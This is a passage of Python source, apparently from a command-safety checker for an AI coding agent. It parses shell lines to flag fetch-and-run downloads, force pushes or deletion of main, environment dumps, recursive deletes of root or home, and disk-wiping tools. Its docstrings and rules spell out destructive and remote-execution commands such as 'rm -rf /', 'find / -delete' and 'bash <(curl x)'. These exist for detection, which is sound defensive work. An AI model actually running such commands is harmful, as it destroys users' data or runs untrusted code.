    """A shell/interpreter/eval (or a substitution used as the command itself) running a ``$(...)``, backtick or
    ``<(...)`` that downloads: ``bash <(curl x)``, ``sh -c "$(curl x)"``."""
    if not argv or not payloads:
        return None
    if not (_is_interpreter(argv[0]) or argv[0].startswith(("$(", "`", "<("))):
        return None
    for payload in payloads:
        inner = parse(payload)
        for s in (*inner.subs, *inner.nested):
            if _command_argv(_tokens(s))[:1] and _command_argv(_tokens(s))[0] in _FETCHERS:
                return "fetch-and-run"
    return None


_MAIN_REFS = frozenset({"main", "master", "refs/heads/main", "refs/heads/master"})


def _is_main_ref(ref: str) -> bool:
    """``ref`` names main/master, in any letter case: this repository's default branch is ``Main``, and the shared
    drvfs/macOS checkouts fold case anyway. Over-denying a branch that differs from main only in case is cheap."""
    return ref.lower() in _MAIN_REFS


def _git_push_check(argv: list[str]) -> str | None:
    """``git push`` with a force flag or a ``+refspec`` onto main/master, ``--delete``/``-d`` or an empty-source
    refspec (``:main``) deleting main/master, or ``--mirror``. A force push without a refspec (the upstream, unknown
    here) is left to the regex layer."""
    if argv[:2] != ["git", "push"]:
        return None
    args = argv[2:]
    if "--mirror" in args:
        return "git-push-mirror"
    force = delete = False
    positional: list[str] = []
    for a in args:
        long_force = a.split("=", 1)[0] in ("--force", "--force-with-lease", "--force-if-includes")
        short = a[1:] if a.startswith("-") and not a.startswith("--") else ""
        if long_force or "f" in short:
            force = True
        if a == "--delete" or "d" in short:
            delete = True
        if not a.startswith("-"):
            positional.append(a)
    # with --delete every operand is a ref to delete (a lone `git push --delete main` too, whatever git reads it as)
    if delete and any(_is_main_ref(p.lstrip("+")) for p in positional):
        return "git-push-delete-main"
    for refspec in positional[1:]:
        src, colon, dst = refspec.lstrip("+").rpartition(":")
        if _is_main_ref(dst) and colon and not src:
            return "git-push-delete-main"
        if _is_main_ref(dst) and (force or refspec.startswith("+")):
            return "git-push-force-main"
    return None


def _env_dump_check(sub: str) -> str | None:
    """``env`` / ``printenv`` / ``export -p`` / ``set`` / ``declare -x`` printing the environment (secrets) to the
    transcript.

    Decided on the *normalised* argv of the simple command ``sub`` (see :func:`normalize_argv`), so that a wrapped run —
    ``env FOO=1 make test``, ``env -u X cmd``, ``env -i cmd``, ``env -C dir cmd`` — is *not* an environment dump: there
    ``env`` only sets up the environment of ``cmd`` and reduces to ``cmd``, whose own checks still apply (``env X=1 rm
    -rf /`` is refused as the rm rule). Only a bare ``env`` / ``printenv`` with no command to run prints the
    environment: it reduces to ``env`` / ``printenv`` itself (``env``, ``env -i``, ``env -u X``, ``env X=1``, ``sudo
    env``, ``FOO=1 env``, ``env -S printenv``, and ``env -S 'X=1'`` / ``env -S -0`` / ``nice env -S X=1``, whose -S
    words are env's own options and assignments). A redirection (``env > file``, ``env 2>/dev/null``) is not a wrapped
    command: the redirect words are dropped first, so those stay refused (a pipe such as ``env | grep`` is already its
    own simple command ``env``).

    The shell builtins that list variables with their values when given no name: ``set``, ``export`` (``-p``, ``-n``,
    ``--``) and ``declare`` / ``typeset`` (``-x``, ``-p``, ``-g``, none, ...); ``export -f`` and ``declare -f``/``-F``
    list functions instead. ``compgen -e`` / ``-v`` print variable names only, never a value, and are left alone."""
    argv = _command_argv(_without_redirects(_tokens(sub)))
    if not argv:
        return None
    name, args = os.path.basename(argv[0]), argv[1:]
    if name in ("env", "printenv") or (name == "set" and not args):
        return "env-dump"
    if name in ("export", "declare", "typeset"):
        options, names = _builtin_options(args)
        if not names and not (set(options) & set("fF")):
            return "env-dump"
    return None


def _builtin_options(args: list[str]) -> tuple[str, list[str]]:
    """The option letters (``-x``/``+x`` alike) of a bash builtin's ``args`` and its operands, which start at the first
    word that is not an option or right after ``--``."""
    letters = ""
    for i, a in enumerate(args):
        if a == "--":
            return letters, args[i + 1 :]
        if len(a) < 2 or a[0] not in "-+":
            return letters, args[i:]
        letters += a[1:]
    return letters, []


_HOME_PWD = re.compile(r"\$\{(HOME|PWD)\}|\$(HOME|PWD)(?![A-Za-z0-9_])")
#: A leading ``~name`` (another user's home), up to the first slash.
_TILDE_USER = re.compile(r"~([A-Za-z_][A-Za-z0-9._-]*)(?=/|$)")


def _user_home(name: str) -> str | None:
    """The home folder of the user ``name`` (``~name``), None when unknown; ``root``'s is ``/root`` when the lookup
    fails (no pwd module, no such entry). Every call is a user database lookup (with sssd or LDAP, a network round
    trip): a check reaches it through _home_of, which caps the lookups and remembers them for that check only."""
    try:
        import pwd  # Unix only

        return pwd.getpwnam(name).pw_dir
    except (ImportError, KeyError, ValueError):
        return "/root" if name == "root" else None


#: How many distinct ``~name`` users one check may look up (see lookup_scope). A command that names more is too long
#: to look them all up: the user database may be a network service, and the lookups ran synchronously in the daemon.
_TILDE_MAX_USERS = 32
#: A ``~name`` at the start of a word (or after ``=``/``:`` in an assignment, a quote or a brace): the names a check
#: gives a place in its budget, in line order.
_TILDE_WORD = re.compile(r"""(?:^|(?<=[\s;&|()<>=:'"`{,]))~([A-Za-z_][A-Za-z0-9._-]*)(?=[/\s;&|()<>'"`},:]|$)""")
#: The users a check has given a place in its budget: name -> home, None (no such user) or _PENDING (not looked up
#: yet). None outside a check. A ContextVar, so a decision in a worker thread or another task has its own.
_TILDE_USERS: ContextVar[dict[str, object] | None] = ContextVar("k3code_tilde_users", default=None)
_PENDING = object()
#: _home_of for a ``~name`` past the budget: whose home it is was not looked up, so where the word goes is unknown.
PAST_BUDGET = object()


@contextmanager
def lookup_scope() -> Iterator[None]:
    """One check's budget of ``~name`` lookups: at most _TILDE_MAX_USERS distinct users, one lookup each. Opened by
    engine.decide and check_parse; a scope already open (check_parse under decide) is reused."""
    if _TILDE_USERS.get() is not None:
        yield
        return
    token = _TILDE_USERS.set({})
    try:
        yield
    finally:
        _TILDE_USERS.reset(token)


def _reserve_users(text: str) -> None:
    """Give the ``~name`` words of ``text`` their places in the open scope's budget in line order, before any of them
    is judged: which names fall past the budget depends on the command alone, not on which check reads a word first
    (``cat ~a/x ~b/x ...; rm -rf ~bin`` has ``~bin`` past it however few words the checks expand)."""
    users = _TILDE_USERS.get()
    if users is None:
        return
    for m in _TILDE_WORD.finditer(text):
        if len(users) >= _TILDE_MAX_USERS:
            return
        name = m.group(1)
        if name != "root" and name != _own_name():
            users.setdefault(name, _PENDING)


@cache
def _own_name() -> str | None:
    """The name of the user this process runs as (one lookup by uid, once), None when unknown."""
    try:
        import pwd  # Unix only

        return pwd.getpwuid(os.getuid()).pw_name
    except (ImportError, KeyError, AttributeError):
        return None


def _home_of(name: str, home: str) -> object:
    """Where ``~name`` goes: a home folder, None for a user the machine does not know, or PAST_BUDGET when the open
    scope has given its _TILDE_MAX_USERS places to other users. ``root`` (``/root``) and the user this process runs
    as (``home``) cost no lookup; outside a scope every name is looked up."""
    if name == "root":
        return "/root"
    if name == _own_name():
        return home
    users = _TILDE_USERS.get()
    if users is None:
        return _user_home(name)
    found = users.get(name, _PENDING if len(users) < _TILDE_MAX_USERS else PAST_BUDGET)
    if found is _PENDING:
        found = users[name] = _user_home(name)
    return found


def past_budget(word: str) -> bool:
    """``word`` starts with a ``~name`` past the open scope's lookup budget: where it goes is unknown."""
    m = _TILDE_USER.match(word) if word.startswith("~") else None
    return bool(m) and _home_of(m.group(1), "") is PAST_BUDGET


def expand_user(path: str) -> str:
    """``os.path.expanduser(path)`` with a ``~name`` looked up within the open scope's budget (see _home_of): past it,
    or for a user the machine does not know, ``path`` is returned as written."""
    if not path.startswith("~") or os.name != "posix":
        return os.path.expanduser(path)
    end = path.find("/")
    end = len(path) if end < 0 else end
    if end == 1:
        return os.path.expanduser(path)  # ~ and ~/x: $HOME
    found = _home_of(path[1:end], os.path.expanduser("~"))
    if not isinstance(found, str):
        return path
    return (found.rstrip("/") + path[end:]) or "/"


def _expand_tilde(word: str, home: str) -> str:
    """``word`` with a leading ``~`` (``home``) or ``~name`` (that user's home, when known and within the lookup
    budget) expanded."""
    if word == "~" or word.startswith("~/"):
        return home + word[1:]
    m = _TILDE_USER.match(word) if word.startswith("~") else None
    user_home = _home_of(m.group(1), home) if m else None
    return user_home + word[m.end() :] if m and isinstance(user_home, str) else word


def expand_vars(word: str, cwd: str | None, home: str) -> str:
    """``word`` with a leading ``~`` or ``~name`` and every ``$HOME``/``${HOME}`` (and ``$PWD``/``${PWD}`` when
    ``cwd`` is known) expanded; other variables stay as written."""
    word = _expand_tilde(word, home)

    def sub(m: re.Match[str]) -> str:
        name = m.group(1) or m.group(2)
        return home if name == "HOME" else (cwd if cwd else m.group(0))

    return _HOME_PWD.sub(sub, word)


def _expand_target(t: str, cwd: str | None, home: str) -> str:
    t = _expand_tilde(t, home)
    t = t.replace("${HOME}", home).replace("$HOME", home)
    if cwd:
        t = t.replace("${PWD}", cwd).replace("$PWD", cwd)
    glob = t.endswith("/*")
    base = t[:-2] if glob else t
    if base:
        base = os.path.normpath(base)
        if base.startswith("//"):
            base = "/" + base.lstrip("/")
    return base.rstrip("/") + "/*" if glob else base  # `/./*` is `/*`


def _reparsed_text(sub: str) -> str:
    """The text a ``cd`` in ``sub`` is finally read from: for ``eval ARGS`` the shell joins the words and parses them
    again, so ``eval 'cd $X'`` and ``eval "cd $X"`` run a ``cd`` whose ``$X`` is UNQUOTED (unset, that is a plain
    ``cd``, home), while ``eval 'cd "$X"'`` still runs a quoted one (``cd ""`` fails). Any other command: ``sub``."""
    pre = _strip_wrappers(_past_reserved(_tokens(sub)))
    if len(pre) > 1 and os.path.basename(pre[0]) == "eval":
        return " ".join(pre[1:])
    return sub


def _unquoted_expansion(sub: str) -> bool:
    """Whether the text ``sub`` has a ``$`` or a backtick outside quotes: an expansion that may give no word at all.
    A ``$(...)``, backtick or ``${...}`` in double quotes is one unit, skipped whole (see _unit_end)."""
    i, n, dquoted = 0, len(sub), False
    while i < n:
        c = sub[i]
        if c == "\\":
            i += 2
            continue
        if c == '"':
            dquoted = not dquoted
        elif c == "'" and not dquoted:
            j = sub.find("'", i + 1)
            i = n if j < 0 else j
        elif c in "$`":
            if not dquoted:
                return True
            end = _unit_end(sub, i)
            if end == -2:
                return True  # an unclosed unit: where the quotes end is unknown
            i = max(i, end)
        i += 1
    return False


#: what follows a ``$`` the shell replaces with a value: a name, ``{``, a digit or a special parameter, and ``[``
#: (``$[x]``, old arithmetic like ``$((x))``: it expands ``x``, and a ``$(...)`` in its value runs)
_PARAM_START = frozenset("_{[@*#?$!-0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ")


def param_expansion(sub: str) -> bool:
    """Whether ``sub`` expands a parameter (``$X``, ``${X:-y}``, ``$1``, ``$@``) or ``$[...]`` outside single quotes. In
    double quotes it is not split, but its value still names what the program gets, not the command line."""
    i, n, dquoted = 0, len(sub), False
    while i < n - 1:
        c = sub[i]
        if c == "\\":
            i += 2
            continue
        if c == '"':
            dquoted = not dquoted
        elif c == "'" and not dquoted:
            j = sub.find("'", i + 1)
            i = n if j < 0 else j
        elif c == "$" and sub[i + 1] in _PARAM_START:
            return True
        i += 1
    return False


def command_substitution(sub: str) -> bool:
    """Whether ``sub`` has a ``$(...)`` or a backtick outside single quotes. In double quotes it still runs, and its
    output becomes words of the command line that no rule saw."""
    i, n, dquoted = 0, len(sub), False
    while i < n:
        c = sub[i]
        if c == "\\":
            i += 2
            continue
        if c == '"':
            dquoted = not dquoted
        elif c == "'" and not dquoted:
            j = sub.find("'", i + 1)
            i = n if j < 0 else j
        elif c == "`" or sub.startswith("$(", i):
            return True
        i += 1
    return False


def shell_expands(sub: str) -> bool:
    """Whether the shell changes the words of ``sub`` after k3code reads them: a parameter expansion
    (:func:`param_expansion`), an unquoted brace group or an unquoted ``$IFS`` split (:func:`_expanded_text`)."""
    if param_expansion(sub):
        return True
    try:
        return _expanded_text(sub) is not None
    except _BraceOverCap:
        return True


#: words a brace expansion of one command line may give before the line counts as too large to check
_BRACE_MAX_WORDS = 4096
#: brace groups one word may expand through, nested or side by side: past it the word counts as too large to check
_BRACE_MAX_DEPTH = 64
_BRACE_SEQ = re.compile(r"(-?\d+)\.\.(-?\d+)(?:\.\.(-?\d+))?|([A-Za-z])\.\.([A-Za-z])(?:\.\.(-?\d+))?")
_IDENT = frozenset("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")
_WORD_BREAK = frozenset(" \t\n;&|()<>")


class _BraceOverCap(Exception):
    """A brace expansion gives more than _BRACE_MAX_WORDS words: the expanded line is not checked word by word."""


def _span_end(text: str, i: int) -> int:
    """Index of the last character of the unit at ``i`` the shell reads whole: an escape, a quoted string, ``$'...'``,
    ``$(...)``, a backtick or ``${...}``; ``i`` for a plain character. An unclosed one runs to the end of the text."""
    c, n = text[i], len(text)
    if c == "\\":
        return min(i + 1, n - 1)
    if c == "'" or text.startswith("$'", i):
        j = text.find("'", i + 1) if c == "'" else i + 2
        while c != "'" and 0 <= j < n and text[j] != "'":
            j += 2 if text[j] == "\\" else 1
        return j if 0 <= j < n else n - 1
    if c == '"':
        j = i + 1
        while j < n and text[j] != '"':
            end = _unit_end(text, j) if text[j] in "$`" else -1
            j = (n if end == -2 else max(j, end)) + 1 + (text[j] == "\\" and end == -1)
        return min(j, n - 1)
    if c in "$`":
        end = _unit_end(text, i)
        return n - 1 if end == -2 else max(i, end)
    return i


def _brace_parts(word: str, i: int) -> tuple[int, list[str] | None]:
    """The ``}`` closing the brace at ``word[i]`` and what the group expands to, or ``(-1, None)`` when it is no group:
    only an unquoted ``,`` or an int..int / char..char sequence makes one (``{}``, ``@{u}``, ``{x}`` stay literal)."""
    j, n, depth, cuts = i + 1, len(word), 0, [i]
    while j < n:
        c = word[j]
        if c == "{":
            depth += 1
        elif c == "}":
            if depth == 0:
                break
            depth -= 1
        elif c == "," and depth == 0:
            cuts.append(j)
        else:
            j = _span_end(word, j)
        j += 1
    if j >= n:
        return -1, None
    if len(cuts) > 1:
        return j, [word[a + 1 : b] for a, b in zip(cuts, [*cuts[1:], j], strict=True)]
    m = _BRACE_SEQ.fullmatch(word[i + 1 : j])
    if not m:
        return -1, None
    lo, hi = (int(m[1]), int(m[2])) if m[1] else (ord(m[4]), ord(m[5]))
    step = abs(int(m[3] or m[6] or 1)) or 1
    if abs(hi - lo) // step >= _BRACE_MAX_WORDS:
        raise _BraceOverCap
    seq = range(lo, hi + (1 if hi >= lo else -1), step if hi >= lo else -step)
    return j, [str(v) if m[1] else chr(v) for v in seq]


def _brace_words(word: str, left: list[int], depth: int = 0) -> list[str]:
    """``word`` brace-expanded as the shell does before any other expansion (``./b/{x,y}`` is ``./b/x ./b/y``). Raises
    _BraceOverCap past _BRACE_MAX_DEPTH groups (each one is a level of recursion here)."""
    if depth > _BRACE_MAX_DEPTH:
        raise _BraceOverCap
    i = 0
    while i < len(word):
        if word[i] == "{":
            close, parts = _brace_parts(word, i)
            if parts is not None:
                out = [w for p in parts for w in _brace_words(word[:i] + p + word[close + 1 :], left, depth + 1)]
                return out
            i += 1
            continue
        i = _span_end(word, i) + 1
    left[0] -= 1
    if left[0] < 0:
        raise _BraceOverCap
    return [word]


def _ifs_split(word: str) -> str:
    """``word`` with every unquoted ``$IFS`` / ``${IFS...}`` a space: the shell splits the word there."""
    out, i, n = [], 0, len(word)
    while i < n:
        end = _span_end(word, i)
        name_end = i + (5 if word.startswith("${IFS", i) else 4 if word.startswith("$IFS", i) else 0)
        if name_end > i and (name_end >= n or word[name_end] not in _IDENT):
            out.append(" ")
            end = end if word[i + 1] == "{" else name_end - 1
        else:
            out.append(word[i : end + 1])
        i = end + 1
    return "".join(out)


def _expanded_text(text: str) -> str | None:
    """``text`` with its unquoted brace groups expanded and its unquoted ``$IFS``/``${IFS...}`` split, as the shell
    does after k3code reads the words, or None when there is nothing to expand. ``$(...)`` and backticks are skipped
    whole (they are nested commands, read on their own). Raises _BraceOverCap past _BRACE_MAX_WORDS words."""
    if "IFS" not in text and "{" not in text:
        return None
    out, i, n, left = [], 0, len(text), [_BRACE_MAX_WORDS]
    while i < n:
        if text[i] in _WORD_BREAK:
            out.append(text[i])
            i += 1
            continue
        j = i
        while j < n and text[j] not in _WORD_BREAK:
            j = _span_end(text, j) + 1
        word = text[i:j]
        out.append(" ".join(_ifs_split(w) for w in _brace_words(word, left)) if "{" in word or "IFS" in word else word)
        i = j
    res = "".join(out)
    return None if res == text else res


def _join_dir(base: str, t: str) -> str:
    """The directory ``cd t`` goes to from ``base``, normalised (``//x`` is ``/x``)."""
    d = os.path.normpath(os.path.join(base, t))
    return "/" + d.lstrip("/") if d.startswith("//") else d


_CDPATH_VALUE = re.compile(r"""\bCDPATH=("[^"]*"|'[^']*'|[^\s;&|()<>]*)""")


def _cdpath_entries(command: str) -> tuple[str, ...] | None:
    """None when neither ``command`` nor the environment mentions CDPATH, else the literal absolute entries of the
    values it is given on the line (``CDPATH=/srv cd app``, ``export CDPATH=/srv``) and in the environment."""
    env = os.environ.get("CDPATH")
    if env is None and "CDPATH" not in command:
        return None
    values = [m.group(1).strip("\"'") for m in _CDPATH_VALUE.finditer(command)]
    entries = [e for v in [*values, env or ""] for e in v.split(":")]
    return tuple(dict.fromkeys(e for e in entries if e.startswith("/") and not any(c in e for c in "$`\\")))


#: How many directories a command line may ``cd`` into (the cwd included) before a relative rm/find target is too many
#: places to read: each is read in every one of them (see _Dirs), so past the cap such a target is denied
#: (``scan-depth``) rather than read thousands of times over.
_CD_MAX_DIRS = 32


@dataclass(frozen=True)
class _Where:
    """The directories a sub may run in, taken at that sub (see _Dirs.where)."""

    dirs: tuple[str | None, ...]
    overflow: bool
    here: str | None
    #: the variables the line had set to literals at that sub: a substitution runs there, not at the end of the line
    known: tuple[tuple[str, tuple[str, ...]], ...] = ()


class _Dirs:
    """The directories a simple command of the line may run in, followed in line order: the cwd and every directory a
    ``cd``/``pushd`` before it went to (``all``). A cd may fail (``cd /; cd /nonexistent; rm -rf *``), run in a
    subshell, a pipeline stage or the background and not take effect (``cd / && (cd tmp) && rm -rf *``), or be
    something else than the builtin (a function, an alias), so no directory ever leaves the set, ``&&`` after a cd
    included. ``here`` is where the line is if every cd took effect (None once unknown): it only resolves the next
    relative cd. A cd to an unquoted variable adds home, which a plain ``cd`` (the variable unset) goes to; ``cd "$X"``
    is ``cd ""``, which fails. ``cdpath`` is None when no CDPATH is in play, else its literal absolute entries (see
    _cdpath_entries): a relative cd may then go to any of them or, through an entry it cannot read, anywhere, read as
    ``/``. A command nested in a sub (a payload, a heredoc script) starts in the directories of that sub (see spawn).

    The cwd itself never leaves the set either, so from a session rooted at $HOME or ``/`` a delete after a cd into a
    harmless directory is refused (``cd build && rm -rf *``, ``cd dist && rm -rf ./*``, ``cd x && find . -delete``,
    ``cd /srv/app && rm -rf ./*``); from a project directory it is allowed. The permission engine asks a person before
    every bash command in such a session anyway.

    Known gaps, left as they are: ``here`` drifts past a cd that did not take effect, so a later relative cd is resolved
    from the wrong place when no dangerous directory is in the set (``cd /usr/local; (cd x); cd ..; rm -rf *``); and a
    line that cds into _CD_MAX_DIRS distinct directories or more has every later relative recursive delete refused
    (``scan-depth``), however harmless. Not modelled either: loops (``for i in a b; do cd .. && rm -rf *; done``) and
    a function body run after a later cd, ``shopt -s cdable_vars``, ``trap 'cd /' DEBUG``, ``. /dev/stdin <<< 'cd /'``,
    an OLDPWD set on the line (``OLDPWD=/; cd /tmp && cd -``) and a symlink made on the line. ``cd build || exit 1;
    rm -rf *`` (the SC2164 idiom) is refused from $HOME or ``/``."""

    def __init__(
        self,
        start: list[str | None],
        here: str | None,
        home: str,
        cdpath: tuple[str, ...] | None = None,
        *,
        overflow: bool = False,
    ) -> None:
        self.home = home
        self.cdpath = cdpath
        self.here = here
        self.all: dict[str | None, None] = dict.fromkeys(start)  # insertion-ordered set
        self.overflow = overflow or len(self.all) > _CD_MAX_DIRS
        self._stack: list[str | None] = []  # pushd's directory stack, for popd
        self.known: dict[str, tuple[str, ...]] = {}  # variables the line set to a literal (see _note_vars)
        self.cond: set[str] = set()  # variables the line assigns where it may not run (see _conditional_names)

    def where(self) -> _Where:
        return _Where(tuple(self.all), self.overflow, self.here, tuple(self.known.items()))

    def spawn(self, wheres: list[_Where]) -> _Dirs:
        """A model for a command nested in the subs taken at ``wheres`` (a payload, a heredoc script): it starts in
        every directory they may run in."""
        if not wheres:
            wheres = [_Where(tuple(self.all), self.overflow, None, tuple(self.known.items()))]
        start = list(dict.fromkeys(d for w in wheres for d in w.dirs))
        heres = {w.here for w in wheres}
        here = heres.pop() if len(heres) == 1 else None
        overflow = any(w.overflow for w in wheres)
        child = _Dirs(start, here, self.home, self.cdpath, overflow=overflow)
        child.known = _merge_known([dict(w.known) for w in wheres])
        child.cond = set(self.cond)
        return child

    def _add(self, d: str) -> None:
        if d not in self.all:
            if len(self.all) >= _CD_MAX_DIRS:
                self.overflow = True
            else:
                self.all[d] = None

    def follow(self, argv: list[str], sub: str) -> None:
        """Take in the simple command ``argv`` (read from the text ``sub``) if it changes directory (cd, pushd,
        popd)."""
        _note_vars(self.known, _tokens(sub), argv, self.cond)
        name = argv[0] if argv else ""
        if self.overflow:
            return  # every later relative delete is scan-depth: where the line goes no longer matters
        if name == "popd":
            self.here = self._stack.pop() if self._stack and len(argv) == 1 else None
            return
        if name not in ("cd", "pushd"):
            return
        operands: list[str] = []
        for a in argv[1:]:
            if not operands and a.startswith("-") and a != "-":
                continue  # -L, -P, -e, -@, --
            operands.append(a)
        if name == "pushd":
            self._stack.append(self.here)
        self._follow_operands(name, operands, sub)

    def _follow_operands(self, name: str, operands: list[str], sub: str) -> None:
        if not operands:
            if name == "cd":
                self._add(self.home)
            self.here = self.home if name == "cd" else None  # pushd alone swaps the top two of the stack
            return
        if past_budget(operands[0]):
            self.overflow = True  # whose home it is was not looked up: the line may go anywhere from here
            return
        t = expand_vars(operands[0], self.here, self.home)
        if name == "cd" and any(c in t for c in "$`") and _unquoted_expansion(_reparsed_text(sub)):
            self._add(self.home)  # unset, `cd $X` is a plain `cd`; `cd "$X"` is `cd ""`, which fails
        if t == "-" or t.startswith("+") or any(c in t for c in "$`~"):
            self.here = None  # OLDPWD, a stack entry (already in the set), a variable, ~user
            return
        if t[:1] == "/":
            self.here = _join_dir("/", t)
            self._add(self.here)
            return
        # relative: from here, or from every directory the line may be in when here is unknown (fail closed)
        bases = [self.here] if self.here is not None else [d for d in self.all if d is not None]
        joined = list(dict.fromkeys(_join_dir(b, t) for b in bases))
        for d in joined:
            self._add(d)
        self.here = joined[0] if len(joined) == 1 else None
        if self.cdpath is not None and t.split("/", 1)[0] not in ("", ".", ".."):
            if len(self.cdpath) >= _CD_MAX_DIRS:
                self.overflow = True  # too many places to go: walking them all for every cd grew with the square
            for entry in ("/", *self.cdpath):  # CDPATH: bash tries its entries for an operand not starting . or ..
                if self.overflow:
                    break
                self._add(_join_dir(entry, t))
            self.here = None  # it may have gone to any of them


def _delete_target_rule(t: str, here: str | None, home: str, above_home: bool = False) -> str | None:
    """The rule a recursive delete of the path word ``t`` run in the directory ``here`` breaks: rm-rf-home for ~, $HOME
    (and, with ``above_home``, a folder above it), rm-rf-root for /, a top-level system dir or a Windows drive (see
    windows_rm_target), or everything in one of those (``/usr/*``). A relative ``t`` is read in ``here`` (``../..`` from
    ``~/projects/demo`` is ``~``), and ``$PWD`` is it."""
    if not t:
        return None
    path = os.path.join(here, t) if here and not t.startswith(("/", "~", "$")) else t
    target = _expand_target(path, here, home)
    folder = (target[:-2] if target.endswith("/*") else target) or "/"  # `/*` is everything in /
    if folder in _DANGEROUS_RM_TARGETS or folder == home:
        own_tilde = "~" in t and not _TILDE_USER.match(t)  # `~root` is root's folder, not home
        homeish = own_tilde or "HOME" in t or path.startswith("/home") or folder == home
        return "rm-rf-home" if homeish else "rm-rf-root"
    if above_home and folder.startswith("/") and home.startswith(folder.rstrip("/") + "/"):
        return "rm-rf-home"
    from .engine import windows_drives  # engine imports this module

    if windows_rm_target(target.lower(), windows_drives()):
        return "rm-rf-root"  # a Windows drive, system folder or profile reached through WSL (issue #169)
    return None


#: ``~N``, ``~+N``, ``~-N``: the N-th entry of the directory stack (``pushd``/``popd``/``dirs``).
_TILDE_STACK = re.compile(r"~[+-]?[0-9]+(?=/|$)")


def _delete_rule_in(t: str, dirs: _Dirs, home: str, above_home: bool = False) -> str | None:
    """:func:`_delete_target_rule` of ``t`` in every directory of ``dirs`` it may run in: a relative ``t`` or one with
    ``$PWD`` depends on it, another is read once. Past _CD_MAX_DIRS directories a relative one is ``scan-depth``."""
    if t in ("~+", "~-") or t.startswith(("~+/", "~-/")):
        t = "$PWD" + t[2:]  # the current or previous directory: one of the set, read in every one
    elif m := _TILDE_STACK.match(t):
        t = "$PWD" + t[m.end() :]  # ~1, ~+1, ~-1: an entry of the directory stack, which is in the set as well
    if past_budget(t):
        return "scan-budget"  # another user's folder whose home was not looked up: it may be any folder (~bin is /bin)
    if t.startswith(("/", "~", "$")) and "PWD" not in t:
        return _delete_target_rule(t, None, home, above_home)
    if dirs.overflow:
        return "scan-depth"
    for here in dirs.all:
        hit = _delete_target_rule(t, here, home, above_home)
        if hit:
            return hit
    return None


def _long_opt(arg: str, name: str, shortest: int) -> bool:
    """``arg`` is the long option ``name`` or a prefix of it at least ``shortest`` long: GNU tools take a unique
    prefix (``rm --rec`` is ``rm --recursive``)."""
    return len(arg) >= shortest and name.startswith(arg)


def _rm_check(argv: list[str], dirs: _Dirs, home: str) -> str | None:
    """``rm`` with a recursive flag on /, ~, $HOME or a top-level system dir, whatever the flag spelling
    (-rf, -fr, -r -f, -R, --recursive, ...) or path spelling (``/.``, ``~/.``, ``/usr/..``, ``$PWD`` at /, ``*`` after
    ``cd /``: see _delete_rule_in)."""
    if not argv or argv[0] != "rm":
        return None
    flags: list[str] = []
    targets: list[str] = []
    done = False
    for t in argv[1:]:
        if not done and t == "--":
            done = True
        elif not done and t.startswith("-") and t != "-":
            flags.append(t)
        else:
            targets.append(t)
    recursive = any(
        _long_opt(t, "--recursive", 3) or (not t.startswith("--") and ("r" in t or "R" in t)) for t in flags
    )
    if not recursive:
        return None
    for t in (r for raw in targets for r in _resolve_target(raw, dirs.known)):  # `X=/; rm -rf $X` is `rm -rf /`
        hit = _delete_rule_in(t, dirs, home)
        if hit:
            return hit
    return None


#: find actions that run a command on every file found, up to a ``;`` or ``+``.
_FIND_EXEC_ACTIONS = frozenset({"-exec", "-execdir", "-ok", "-okdir"})


def _find_check(argv: list[str], dirs: _Dirs, home: str) -> str | None:
    """``find`` deleting what it finds (``-delete``, or ``-exec``/``-execdir``/``-ok``/``-okdir`` running rm) under
    a start path an ``rm -rf`` of which is refused (see _rm_check) or a folder above home: ``find ~ -delete``, ``find
    $HOME -exec rm -rf {} +``, ``find / -delete``. No start path is ``.``, which after ``cd /`` is the root."""
    if not argv or argv[0] != "find":
        return None
    i = 1
    while i < len(argv) and (argv[i] in ("-H", "-L", "-P") or argv[i][:2] in ("-D", "-O")):
        i += 2 if argv[i] == "-D" else 1  # the options before the start paths (``-D debugopts``, ``-O3``)
    paths: list[str] = []
    while i < len(argv) and not argv[i].startswith("-") and argv[i] not in ("(", "!", ","):
        paths.append(argv[i])
        i += 1
    expr = argv[i:]
    deletes = "-delete" in expr
    k = 0
    while not deletes and k < len(expr):
        if expr[k] in _FIND_EXEC_ACTIONS:
            # the command runs up to the `;` or `+` that ends the action, and the next action starts after it (an
            # `-exec` in the command is one of its words): every word is read once
            end = k + 1
            while end < len(expr) and expr[end] not in (";", "+"):
                end += 1
            deletes = _command_argv(expr[k + 1 : end])[:1] == ["rm"]
            k = end
        k += 1
    if not deletes:
        return None
    for p in paths or ["."]:
        hit = _delete_rule_in(p, dirs, home, above_home=True)
        if hit:
            return hit
    return None


def _xargs_rm_check(pipelines: list[list[str]], dirs: _Dirs, home: str) -> str | None:
    """``... | xargs rm -rf``: xargs adds what the earlier stages of the pipeline print to rm's arguments, so a word of
    theirs that rm -rf must not get (``echo ~ | xargs rm -rf``, ``find $HOME | xargs rm -r``) is checked as one of
    rm's targets (see _rm_check). Each printed word is checked once, as it is printed: the first one that hits stands
    for them all."""
    for stages in pipelines:
        if len(stages) < 2 or not any("xargs" in s for s in stages[1:]):
            continue
        bad: str | None = None  # the first printed word an rm -r must not get
        for stage in stages:
            argv = _command_argv(_tokens(stage))
            if bad is not None and argv[:1] == ["rm"] and "xargs" in stage:
                words = [os.path.basename(t) for t in _tokens(stage)]
                fed = "rm" in words and "xargs" in words[: words.index("rm")]  # xargs runs this rm
                if fed and (hit := _rm_check([*argv, "--", bad], dirs, home)):
                    return hit
            if bad is None:
                bad = next((w for w in argv[1:] if _delete_rule_in(w, dirs, home)), None)
    return None


#: Whole disks and partitions (not /dev/null, /dev/zero, /dev/tty or a loop device a test image lives on).
_BLOCK_DEVICE = re.compile(
    r"^/dev/(?:sd[a-z]+|hd[a-z]+|vd[a-z]+|xvd[a-z]+|nvme\d+n\d+|mmcblk\d+|dm-\d+|md\d+|mapper/.+|disk/by-[\w-]+/.+)"
    r"(?:p?\d+)?$"
)
#: Programs that repartition, relabel or wipe the device they are given, and the read-only options that only list it.
#: The tool is read-only only when EVERY flag it is given is in its set (an allowlist: a destructive flag next to a
#: listing one, as in ``sgdisk -p -Z``, or no flag at all, as in ``sfdisk < table``, is a write).
_DISK_TOOLS: dict[str, frozenset[str]] = {
    "mkswap": frozenset(),
    "shred": frozenset(),
    "blkdiscard": frozenset(),
    "sfdisk": frozenset(
        {
            "-l",
            "--list",
            "-s",
            "--show-size",
            "-d",
            "--dump",
            "-J",
            "--json",
            "-g",
            "-V",
            "--verify",
            "-F",
            "--list-free",
        }
    ),
    "fdisk": frozenset({"-l", "--list", "-s"}),
